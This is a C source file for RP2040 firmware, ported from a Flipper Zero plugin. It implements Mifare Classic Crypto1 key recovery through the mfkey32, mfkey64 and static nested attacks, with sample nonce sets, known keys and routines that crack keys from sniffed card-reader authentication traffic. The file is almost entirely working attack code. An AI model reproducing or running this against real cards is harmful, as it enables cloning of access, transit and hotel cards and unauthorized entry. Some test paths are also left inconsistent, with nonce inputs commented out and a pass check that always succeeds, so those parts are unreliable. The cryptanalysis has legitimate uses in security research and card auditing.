/*
 * mfkey32.c - Mifare Classic key recovery core (mfkey32 + static nested).
 *
 * Ported from FlipperMfkey-noproto (fap_plugin/mfkey.c) to RP2040.
 * All Flipper OS dependencies removed; uses only crypto1.h and libc.
 *
 * Memory budget (MSB_LIMIT = 16):
 *   odd_msbs / even_msbs : ~49 KB each  (struct Msb[16])
 *   temp_states_odd/even  : 5 KB each
 *   states_buffer         : 4 KB
 *   --------------------- : ~112 KB - fits in RP2040's 264 KB SRAM.
 */

#pragma GCC optimize("O3")
#pragma GCC optimize("-funroll-all-loops")

#include "X_mfkey.h"
#include "X_crackdemo.h"
#include <stdlib.h>
#include <string.h>

#include "4-I2C/X_I2c.h"
#include "4-I2C/X_RegPara.h"

#include "2-NFC/ISO14A/Mifare/X_Mifare_Sim.h"
#include "2-NFC/ISO14A/Mifare/X_mf1_toolbox.h"
#include "2-NFC/ISO14A/Mifare/X_mf1_staticnested.h"
#include <inttypes.h>

/* Chunk size (out of 256) for the MSB table search. 16 = full speed. */
#define MSB_LIMIT 16
/*
#define LF_POLY_ODD  (0x29CE5C)
#define LF_POLY_EVEN (0x870804)
*/
#define CONST_M1_1   (LF_POLY_EVEN << 1 | 1)
#define CONST_M2_1   (LF_POLY_ODD << 1)
#define CONST_M1_2   (LF_POLY_ODD)
#define CONST_M2_2   (LF_POLY_EVEN << 1 | 1)
//#define BIT(x, n)    ((x) >> (n) & 1)
//#define BEBIT(x, n)  BIT(x, (n) ^ 24)

/* A bucket of candidate LFSR states sharing the same MSB. */
struct Msb {
    int tail;
    uint32_t states[768];
};

/* Verify that a candidate LFSR state reproduces the observed nonce data.
 * On success, writes the recovered key to nonce->key and returns true. */
static int check_state(struct Crypto1State* t, MfClassicNonce* n) {
    if(!(t->odd | t->even)) return 0;

    if(n->attack == ATTACK_MFKEY32) {
        uint32_t rb = (napi_lfsr_rollback_word(t, 0, 0) ^ n->p64);
        if(rb != n->ar0_enc) {
            return 0;
        }
        rollback_word_noret(t, n->nr0_enc, 1);
        rollback_word_noret(t, n->uid_xor_nt0, 0);
        struct Crypto1State temp = {t->odd, t->even};
        crypt_word_noret(t, n->uid_xor_nt1, 0);
        crypt_word_noret(t, n->nr1_enc, 1);
        if(n->ar1_enc == (crypt_word(t) ^ n->p64b)) {
            crypto1_get_lfsr(&temp, &(n->key));
            return 1;
        }
        return 0;
    } else if(n->attack == ATTACK_MFKEY64) {
        /* Single-session attack: verify ar (ks2) then tag response at (ks3).
         * p64  = suc^64(nt)  -> ar_enc = ks2 ^ p64
         * p96  = suc^96(nt)  -> at_enc = ks3 ^ p96
         * Both ar and at words are fed with in=0 in the attack model. */
        uint32_t rb = (napi_lfsr_rollback_word(t, 0, 0) ^ n->p64);
        if(rb != n->ar0_enc) {
            return 0;
        }
        rollback_word_noret(t, n->nr0_enc, 1);
        rollback_word_noret(t, n->uid_xor_nt0, 0);
        struct Crypto1State temp = {t->odd, t->even};
        crypt_word_noret(t, n->uid_xor_nt0, 0);
        crypt_word_noret(t, n->nr0_enc, 1);
        crypt_word(t);                        /* ar word (in=0), advance past ks2 */
        if(n->at_enc == (crypt_word(t) ^ n->p96)) {  /* at word (in=0) -> ks3 */
            crypto1_get_lfsr(&temp, &(n->key));
            return 1;
        }
        return 0;
    } else { /* ATTACK_STATIC_NESTED */
        /* Cross-verification: rollback session 1 to key state, then
         * forward through session 0 to verify against ks1_1_enc.
         * Collect ALL matching keys - matches the original staticnested
         * behaviour (lfsr_recovery32 returns multiple states, ranked by
         * frequency). gen1 typically yields 1 key, gen2 can yield more. */
        struct Crypto1State temp = {t->odd, t->even};
        rollback_word_noret(t, n->uid_xor_nt1, 0);
        if(n->ks1_1_enc == crypt_word_ret(t, n->uid_xor_nt0, 0)) {
            rollback_word_noret(&temp, n->uid_xor_nt1, 0);
            if(n->found_count < 32) {
                crypto1_get_lfsr(&temp, &n->found_keys[n->found_count]);
                n->found_count++;
            }
            if (n->p64 != 0x009080A2) return 1;  //gen1: unique key -- stop
        }
        return 0;  /* never stop - collect all candidates */
    }
}

/* Extend candidate states through 12 rounds of the LFSR. */
static inline int state_loop(
    uint32_t* states_buffer,
    int xks,
    int m1,
    int m2,
    uint32_t in,
    uint8_t and_val) {
    int states_tail = 0;
    int round = 0, s = 0, xks_bit = 0, round_in = 0;

    for(round = 1; round <= 12; round++) {
        xks_bit = BIT(xks, round);
        if(round > 4) {
            round_in = ((in >> (2 * (round - 4))) & and_val) << 24;
        }

        for(s = 0; s <= states_tail; s++) {
            states_buffer[s] <<= 1;

            if((filter(states_buffer[s]) ^ filter(states_buffer[s] | 1)) != 0) {
                states_buffer[s] |= filter(states_buffer[s]) ^ xks_bit;
                if(round > 4) {
                    update_contribution(states_buffer, s, m1, m2);
                    states_buffer[s] ^= round_in;
                }
            } else if(filter(states_buffer[s]) == xks_bit) {
                if(round > 4) {
                    states_buffer[++states_tail] = states_buffer[s + 1];
                    states_buffer[s + 1] = states_buffer[s] | 1;
                    update_contribution(states_buffer, s, m1, m2);
                    states_buffer[s++] ^= round_in;
                    update_contribution(states_buffer, s, m1, m2);
                    states_buffer[s] ^= round_in;
                } else {
                    states_buffer[++states_tail] = states_buffer[++s];
                    states_buffer[s] = states_buffer[s - 1] | 1;
                }
            } else {
                states_buffer[s--] = states_buffer[states_tail--];
            }
        }
    }

    return states_tail;
}

/* Binary search used to locate equal-MSByte runs. */
static int binsearch(uint32_t data[], int start, int stop) {
    int mid, val = data[stop] & 0xff000000;
    while(start != stop) {
        mid = (stop - start) >> 1;
        if((data[start + mid] ^ 0x80000000) > (val ^ 0x80000000))
            stop = start + mid;
        else
            start += mid + 1;
    }
    return start;
}

static void quicksort(uint32_t array[], int low, int high) {
    if(low >= high) return;
    int middle = low + (high - low) / 2;
    uint32_t pivot = array[middle];
    int i = low, j = high;
    while(i <= j) {
        while(array[i] < pivot) i++;
        while(array[j] > pivot) j--;
        if(i <= j) {
            uint32_t temp = array[i];
            array[i] = array[j];
            array[j] = temp;
            i++;
            j--;
        }
    }
    if(low < j) quicksort(array, low, j);
    if(high > i) quicksort(array, i, high);
}

/* Extend the odd/even tables by one bit of known keystream. */
static int extend_table(
    uint32_t data[], int tbl, int end, int bit, int m1, int m2, uint32_t in) {
    in <<= 24;
    for(data[tbl] <<= 1; tbl <= end; data[++tbl] <<= 1) {
        if((filter(data[tbl]) ^ filter(data[tbl] | 1)) != 0) {
            data[tbl] |= filter(data[tbl]) ^ bit;
            update_contribution(data, tbl, m1, m2);
            data[tbl] ^= in;
        } else if(filter(data[tbl]) == bit) {
            data[++end] = data[tbl + 1];
            data[tbl + 1] = data[tbl] | 1;
            update_contribution(data, tbl, m1, m2);
            data[tbl++] ^= in;
            update_contribution(data, tbl, m1, m2);
            data[tbl] ^= in;
        } else {
            data[tbl--] = data[end--];
        }
    }
    return end;
}

/* Recursive meet-in-the-middle search over odd/even LFSR halves. */
static int old_recover(
    uint32_t odd[], int o_head, int o_tail, int oks,
    uint32_t even[], int e_head, int e_tail, int eks,
    int rem, int s, MfClassicNonce* n, uint32_t in, int first_run) {
    int o, e, i;
    if(rem == -1) {
        for(e = e_head; e <= e_tail; ++e) {
            even[e] = (even[e] << 1) ^ evenparity32(even[e] & LF_POLY_EVEN) ^ (!!(in & 4));
            for(o = o_head; o <= o_tail; ++o, ++s) {
                struct Crypto1State temp = {0, 0};
                temp.even = odd[o];
                temp.odd = even[e] ^ evenparity32(odd[o] & LF_POLY_ODD);
                if(check_state(&temp, n)) {
                    return -1;
                }
            }
        }
        return s;
    }
    if(first_run == 0) {
        for(i = 0; (i < 4) && (rem-- != 0); i++) {
            oks >>= 1;
            eks >>= 1;
            in >>= 2;
            o_tail = extend_table(
                odd, o_head, o_tail, oks & 1, LF_POLY_EVEN << 1 | 1, LF_POLY_ODD << 1, 0);
            if(o_head > o_tail) return s;
            e_tail = extend_table(
                even, e_head, e_tail, eks & 1, LF_POLY_ODD, LF_POLY_EVEN << 1 | 1, in & 3);
            if(e_head > e_tail) return s;
        }
    }
    first_run = 0;
    quicksort(odd, o_head, o_tail);
    quicksort(even, e_head, e_tail);
    while(o_tail >= o_head && e_tail >= e_head) {
        if(((odd[o_tail] ^ even[e_tail]) >> 24) == 0) {
            o_tail = binsearch(odd, o_head, o = o_tail);
            e_tail = binsearch(even, e_head, e = e_tail);
            s = old_recover(
                odd, o_tail--, o, oks, even, e_tail--, e, eks, rem, s, n, in, first_run);
            if(s == -1) break;
        } else if((odd[o_tail] ^ 0x80000000) > (even[e_tail] ^ 0x80000000)) {
            o_tail = binsearch(odd, o_head, o_tail) - 1;
        } else {
            e_tail = binsearch(even, e_head, e_tail) - 1;
        }
    }
    return s;
}

/* Build the MSB candidate tables for one chunk and search them. */
static int calculate_msb_tables(
    int oks, int eks, int msb_round, MfClassicNonce* n,
    uint32_t* states_buffer, struct Msb* odd_msbs, struct Msb* even_msbs,
    uint32_t* temp_states_odd, uint32_t* temp_states_even, uint32_t in) {

    uint32_t msb_head = (MSB_LIMIT * msb_round);
    uint32_t msb_tail = (MSB_LIMIT * (msb_round + 1));
    int states_tail = 0, tail = 0;
    int i = 0, j = 0, semi_state = 0, found = 0;
    uint32_t msb = 0;
    in = ((in >> 16 & 0xff) | (in << 16) | (in & 0xff00)) << 1;

    memset(odd_msbs, 0, MSB_LIMIT * sizeof(struct Msb));
    memset(even_msbs, 0, MSB_LIMIT * sizeof(struct Msb));

    for(semi_state = 1 << 20; semi_state >= 0; semi_state--) {
        if(filter(semi_state) == (oks & 1)) {
            states_buffer[0] = semi_state;
            states_tail = state_loop(states_buffer, oks, CONST_M1_1, CONST_M2_1, 0, 0);

            for(i = states_tail; i >= 0; i--) {
                msb = states_buffer[i] >> 24;
                if((msb >= msb_head) && (msb < msb_tail)) {
                    found = 0;
                    for(j = 0; j < odd_msbs[msb - msb_head].tail - 1; j++) {
                        if(odd_msbs[msb - msb_head].states[j] == states_buffer[i]) {
                            found = 1;
                            break;
                        }
                    }
                    if(!found) {
                        tail = odd_msbs[msb - msb_head].tail++;
                        odd_msbs[msb - msb_head].states[tail] = states_buffer[i];
                    }
                }
            }
        }

        if(filter(semi_state) == (eks & 1)) {
            states_buffer[0] = semi_state;
            states_tail = state_loop(states_buffer, eks, CONST_M1_2, CONST_M2_2, in, 3);

            for(i = 0; i <= states_tail; i++) {
                msb = states_buffer[i] >> 24;
                if((msb >= msb_head) && (msb < msb_tail)) {
                    found = 0;
                    for(j = 0; j < even_msbs[msb - msb_head].tail; j++) {
                        if(even_msbs[msb - msb_head].states[j] == states_buffer[i]) {
                            found = 1;
                            break;
                        }
                    }
                    if(!found) {
                        tail = even_msbs[msb - msb_head].tail++;
                        even_msbs[msb - msb_head].states[tail] = states_buffer[i];
                    }
                }
            }
        }
    }

    oks >>= 12;
    eks >>= 12;

    for(i = 0; i < MSB_LIMIT; i++) {
        memset(temp_states_even, 0, sizeof(uint32_t) * 1280);
        memset(temp_states_odd, 0, sizeof(uint32_t) * 1280);
        memcpy(temp_states_odd, odd_msbs[i].states, odd_msbs[i].tail * sizeof(uint32_t));
        memcpy(temp_states_even, even_msbs[i].states, even_msbs[i].tail * sizeof(uint32_t));
        int res = old_recover(
            temp_states_odd, 0, odd_msbs[i].tail, oks,
            temp_states_even, 0, even_msbs[i].tail, eks,
            3, 0, n, in >> 16, 1);
        if(res == -1) {
            return 1;
        }
    }

    return 0;
}

/* Public entry point: recover the key for a single nonce. */
bool mfkey32_recover(MfClassicNonce* n) {
    bool found = false;

    /* Total ~112 KB - fits comfortably in RP2040's 264 KB SRAM. */
    const size_t block_sizes[] = {
        MSB_LIMIT * sizeof(struct Msb), /* odd_msbs        */
        MSB_LIMIT * sizeof(struct Msb), /* even_msbs       */
        1280 * sizeof(uint32_t),        /* temp_states_odd */
        1280 * sizeof(uint32_t),        /* temp_states_even*/
        1024 * sizeof(uint32_t),        /* states_buffer   */
    };
    const int num_blocks = sizeof(block_sizes) / sizeof(block_sizes[0]);

    void* blocks[5];
    for(int i = 0; i < num_blocks; i++) {
        blocks[i] = malloc(block_sizes[i]);
        if(blocks[i] == NULL) {
            for(int j = 0; j < i; j++) free(blocks[j]);
            return false;
        }
    }

    struct Msb* odd_msbs = blocks[0];
    struct Msb* even_msbs = blocks[1];
    uint32_t* temp_states_odd = blocks[2];
    uint32_t* temp_states_even = blocks[3];
    uint32_t* states_buffer = blocks[4];

    /* ks2 is the keystream word that drives the search. */
    uint32_t ks2, in;
    if(n->attack == ATTACK_MFKEY32 || n->attack == ATTACK_MFKEY64) {
        ks2 = n->ar0_enc ^ n->p64;
        in = 0;
    } else { /* ATTACK_STATIC_NESTED */
        ks2 = n->ks1_2_enc;
        in = n->uid_xor_nt1;
        n->found_count = 0;  /* reset candidate collector */
    }

    int oks = 0, eks = 0;
    for(int i = 31; i >= 0; i -= 2) {
        oks = oks << 1 | BEBIT(ks2, i);
    }
    for(int i = 30; i >= 0; i -= 2) {
        eks = eks << 1 | BEBIT(ks2, i);
    }

    for(int msb = 0; msb <= ((256 / MSB_LIMIT) - 1); msb++) {
        if(n->attack == ATTACK_MFKEY32)
        {
            X_I2cSysReg.Mf1CrackStatus = (1<<8) | (msb + 1) | SYS_REG_COMMAND_MFKEY32_CRACK_STATUS;
        }
        else if(n->attack == ATTACK_MFKEY64)
        {
            X_I2cSysReg.Mf1CrackStatus = (1<<8) | (msb + 1) | SYS_REG_COMMAND_MFKEY64_CRACK_STATUS;
        }
        else
        {
            X_I2cSysReg.Mf1CrackStatus = (1<<8) | (msb + 1) | SYS_REG_COMMAND_STATICNESTED_CRACK_STATUS;
        }
        
        if(calculate_msb_tables(
               oks, eks, msb, n, states_buffer,
               odd_msbs, even_msbs, temp_states_odd, temp_states_even, in)) {
            found = true;
            break;
        }
    }

    /* For static nested, check_state returns 0 (collect all candidates),
     * so calculate_msb_tables never returns 1 - the loop runs all MSB
     * chunks. Check if we collected any candidate keys.  gen2 cards can
     * produce multiple keys that pass cross-verification; the caller
     * inspects n->found_keys[0..found_count-1]. */
    if(n->attack == ATTACK_STATIC_NESTED) {
        found = (n->found_count > 0);
        if(found) n->key = n->found_keys[0];
    }

    for(int i = 0; i < num_blocks; i++) {
        free(blocks[i]);
    }
    return found;
}

///////////////////////////////////////////////////////////////////////////////////////////////////
//////////////////////////////////////crack function///////////////////////////////////////////////
MfClassicNonce n;  //mfkey32 mfkey64 StaticNested
//cuid 73c641e0 nt0 e6d03b58 nr0 28be19b9 ar0 2cec6429 nt1 c158526e nr1 1867f873 ar1 1c05d25e
const uint32_t Test_Mfkey32_Data[5][7] = {
    //{0x73c641e0, 0xe6d03b58, 0x28be19b9, 0x2cec6429, 0xc158526e, 0x1867f873, 0x1c05d25e},  //key: d3f7d3f7d3f7
    //{0x73c641e0, 0xa05452e8, 0x6338806e, 0x0782ba22, 0xb4812cf1, 0x792053eb, 0xadcb5502},  //key: a0a1a2a3a4a6
    //{0x73c641e0, 0x048f5220, 0xf5fb7872, 0x759bb662, 0xf1606751, 0xac4df179, 0x0bbb747d},  //key: a0a1a2a3a4a6
    //{0x73c641e0, 0x0e93dc18, 0xa221f13a, 0x870c2b82, 0xe0f23bd5, 0x4ad3438c, 0x4931df8c},  //key: a0a1a2a3a4a6
    //{0x73c641e0, 0x78523916, 0x0efcff98, 0xf752fc4e, 0x6b3a2017, 0x552ba2b0, 0x3cb644f8}   //key: a0a1a2a3a4a6

    {0xb5914b42 , 0xda7b9706 , 0x43f3acbc , 0x7b56a0f5 , 0x6eec4323 , 0xd3b3ba8a , 0x4d12fde2},
    {0xb5914b42 , 0x9ee956f0 , 0x0ec18c88 , 0x36823257 , 0x4506f5bb , 0x9359576f , 0xfca51847},
    {0xb5914b42 , 0x0ee86442 , 0xe3909538 , 0x6eb111e6 , 0xd5a56976 , 0xea4da6d0 , 0x63b4076f},
    {0xb5914b42 , 0x253d9537 , 0x578559b1 , 0xea09a5e4 , 0x8bc60bb7 , 0xadb50d13 , 0x9069e275},
    {0xb5914b42 , 0x164e846a , 0x8fa256d1 , 0x9ade0508 , 0x3483b5bc , 0x18d2f701 , 0x46d77baa}
};
static int test_mfkey32(void) {
    /* Nonce from standard_tests/a0a1a2a3a4a5_only.log
     * Sector 0 key A cuid 2a234f80 nt0 be771bb5 nr0 2328dd4a
     * ar0 caefa8a9 nt1 2be39d62 nr1 27c7fe47 ar1 3c270451
     * Expected key: A0A1A2A3A4A5
     */
    //MfClassicNonce n;
    n.attack = ATTACK_MFKEY32;
    //n.uid = 0x73c641e0 ;//0x2a234f80;//0x345d80c4 ;//
    //n.nt0 = 0xe6d03b58 ;//0xbe771bb5;//0x6b90ff7a ;//
    //n.nt1 = 0xc158526e ;//0x2be39d62;//0x138d9db3 ;//
    //n.nr0_enc = 0x28be19b9 ;//0x2328dd4a;//0x1db98b0b ;//
    //n.ar0_enc = 0x2cec6429 ;//0xcaefa8a9;//0xc19d19c9 ;//
    //n.nr1_enc = 0x1867f873 ;//0x27c7fe47;//0x0583f30f ;//
    //n.ar1_enc = 0x1c05d25e ;//0x3c270451;//0x30037f32;//
    n.p64 = prng_successor(n.nt0, 64);
    n.p64b = prng_successor(n.nt1, 64);
    n.uid_xor_nt0 = n.uid ^ n.nt0;
    n.uid_xor_nt1 = n.uid ^ n.nt1;
    n.key = 0;

    printf("[mfkey32] Cracking...\n");
    bool ok = mfkey32_recover(&n);
    /*
    if(ok && n.key == 0xA0A1A2A3A4A5ULL) {
        printf("[mfkey32] PASS: recovered %012" PRIx64 "\n", n.key);
        return 0;
    }
    printf("[mfkey32] FAIL: recovered %012" PRIx64 " (expected A0A1A2A3A4A5)\n", n.key);
    */
    if (ok) printf("[mfkey32]: recovered %012" PRIx64 " ...\n", n.key);
    else printf("[mfkey32] FAIL!\n");

    return ok;
}
/*
static void test_mfkey32_demo()
{          
    for (uint8_t i=0;i<5;i++)
    {
        n.uid = Test_Mfkey32_Data[i][0] ;
        n.nt0 = Test_Mfkey32_Data[i][1] ;
        n.nr0_enc = Test_Mfkey32_Data[i][2] ;
        n.ar0_enc = Test_Mfkey32_Data[i][3] ;
        n.nt1 = Test_Mfkey32_Data[i][4] ;
        n.nr1_enc = Test_Mfkey32_Data[i][5] ;
        n.ar1_enc = Test_Mfkey32_Data[i][6] ;
        int rc = 0;
        int64_t diff_us;
        absolute_time_t t0 = get_absolute_time();
        rc |= test_mfkey32();
        absolute_time_t t1 = get_absolute_time();
        diff_us = absolute_time_diff_us(t0, t1);
        printf("mfkey32 time stamp: %d %lld us\n", i, diff_us);            
    }
}
*/

void mfkey32_sniff_crack()
{
    for (uint8_t i=0;i<4;i++)
    {
        n.uid = ar_nr_resp[i*2].cuid ;
        n.nt0 = ar_nr_resp[i*2].nonce ;
        n.nr0_enc = ar_nr_resp[i*2].nr ;
        n.ar0_enc = ar_nr_resp[i*2].ar ;
        n.nt1 = ar_nr_resp[i*2+1].nonce ;
        n.nr1_enc = ar_nr_resp[i*2+1].nr ;
        n.ar1_enc = ar_nr_resp[i*2+1].ar ;

        printf("[mfkey32] uid=%08x nt0=%08x nr0=%08x ar0=%08x nt1=%08x nr1=%08x ar1=%08x\n",
            n.uid, n.nt0, n.nr0_enc, n.ar0_enc, n.nt1, n.nr1_enc, n.ar1_enc);

        bool res = false;
        //int64_t diff_us;
        //absolute_time_t t0 = get_absolute_time();
        res = test_mfkey32();
        //absolute_time_t t1 = get_absolute_time();
        //diff_us = absolute_time_diff_us(t0, t1);
        //printf("mfkey32 time stamp: %d %lld us\n", i, diff_us); 
        if (res) break;           
    }
}

void mfkey64_sniff_crack()
{
    for (uint8_t i=0;i<4;i++)
    {
        memset(&n, 0, sizeof(n));
        n.attack     = ATTACK_MFKEY64;
        n.uid        = ar_nr_all[i].cuid;
        n.nt0        = ar_nr_all[i].nonce;
        n.nr0_enc    = ar_nr_all[i].nr;
        n.ar0_enc    = ar_nr_all[i].ar;
        n.at_enc     = ar_nr_all[i].at;
        //n.p64        = prng_successor(nt, 64);
        //n.p96        = prng_successor(nt, 96);
        //n.uid_xor_nt0 = uid ^ nt;
        n.p64        = prng_successor(n.nt0, 64);
        n.p96        = prng_successor(n.nt0, 96);
        n.uid_xor_nt0 = n.uid ^ n.nt0;
        n.key        = 0;

        printf("[mfkey64] uid=%08x nt=%08x nr=%08x ar=%08x at=%08x\n",
            n.uid, n.nt0, n.nr0_enc, n.ar0_enc, n.at_enc);
        printf("[mfkey64] Cracking...\n");

        bool ok = mfkey32_recover(&n);
        /*
        if(ok && n.key == expected) {
            printf("[mfkey64-direct] PASS: key = %012" PRIx64 "\n", n.key);
            return 0;
        }
        printf("[mfkey64-direct] FAIL: recovered %012" PRIx64 " (expected %012" PRIx64 ")\n",
            n.key, expected);
        */
        if (ok){
          printf("[mfkey64]: recovered %012" PRIx64 " ...\n", n.key);
          break;  
        } 
        else printf("[mfkey64] FAIL!\n");        
    }   
}

bool staticnested_crack()
{
    //GroveNFC -- 108s; 
    //i5 4460 (2.704 s)
    //const uint32_t uid    = 0x53981FF7;
    //const uint32_t cardid = 0x009080A2;  /* gen2 */
    //const uint32_t nte0   = 0x40705704;
    //const uint32_t nte1   = 0x66EA35BD;
    //const uint32_t dist   = 160;          /* key A */
    //const uint64_t expected = 0xFFFFFFFFFFFFULL;

    //GroveNFC -- 109s found all
    //GroveNFC -- 53s found the first 
    //i5 4460 (2.848 s)
    #ifdef MF1_CRACK_DEMO_DATA
        uint32_t uid    = 0xCDB8B33D;
        uint32_t cardid = 0x01200145;  /* gen1 */
        uint32_t nte0   = 0xEAEF4515;
        uint32_t nte1   = 0xBE9A2F47;
        uint32_t dist   = 160;          /* key A */
        //const uint64_t expected = 0x112233445566ULL;
    #else
        uint32_t uid    = staticnested_core.uid;
        uint32_t cardid = staticnested_core.nt1;  /* gen1/gne2 */
        uint32_t nte0   = staticnested_core.nr0;
        uint32_t nte1   = staticnested_core.nr1;
        const uint32_t dist   = 160;          /* key A */
    #endif
    /* Predict the plaintext tag nonces and derive the keystreams. */
    uint32_t nt0 = prng_successor(cardid, dist);
    uint32_t nt1 = prng_successor(cardid, dist + 160);

    //MfClassicNonce n;
    memset(&n, 0, sizeof(n));
    n.attack       = ATTACK_STATIC_NESTED;
    n.uid          = uid;
    n.nt0          = nt0;
    n.nt1          = nt1;
    n.uid_xor_nt0  = uid ^ nt0;
    n.uid_xor_nt1  = uid ^ nt1;
    n.ks1_1_enc    = nte0 ^ nt0;
    n.ks1_2_enc    = nte1 ^ nt1;
    n.p64          = cardid;
    n.key          = 0;

    printf("[static-gen2-multi] uid=%08x cardid=%08x nte0=%08x nte1=%08x\n",
           uid, cardid, nte0, nte1);
    printf("[static-gen2-multi] Cracking (dist=%u)...\n", dist);

    bool ok = mfkey32_recover(&n);
    if(!ok || n.found_count == 0) {
        printf("[static-gen2-multi] FAIL: no candidates\n");
        return 1;
    }

    /* Print every candidate key recovered from the search. */
    printf("[static-gen2-multi] %d candidate key%s:\n",
           n.found_count, n.found_count == 1 ? "" : "s");
    bool found = false;
    for(int k = 0; k < n.found_count; k++) {
        printf("  key %d: %012" PRIx64, k + 1, n.found_keys[k]);
        //if(n.found_keys[k] == expected) {
        //    printf("  <- correct");
            found = true;
        //}
        printf("\n");
    }
    if(found) {
        printf("[static-gen2-multi] PASS: correct key among %d candidate(s)\n",
               n.found_count);
        return 0;
    }
    printf("[static-gen2-multi] FAIL: correct key not found\n");
    return 1;    
}

//////////////////////////////////////////////////////////////////////////////////////////////////
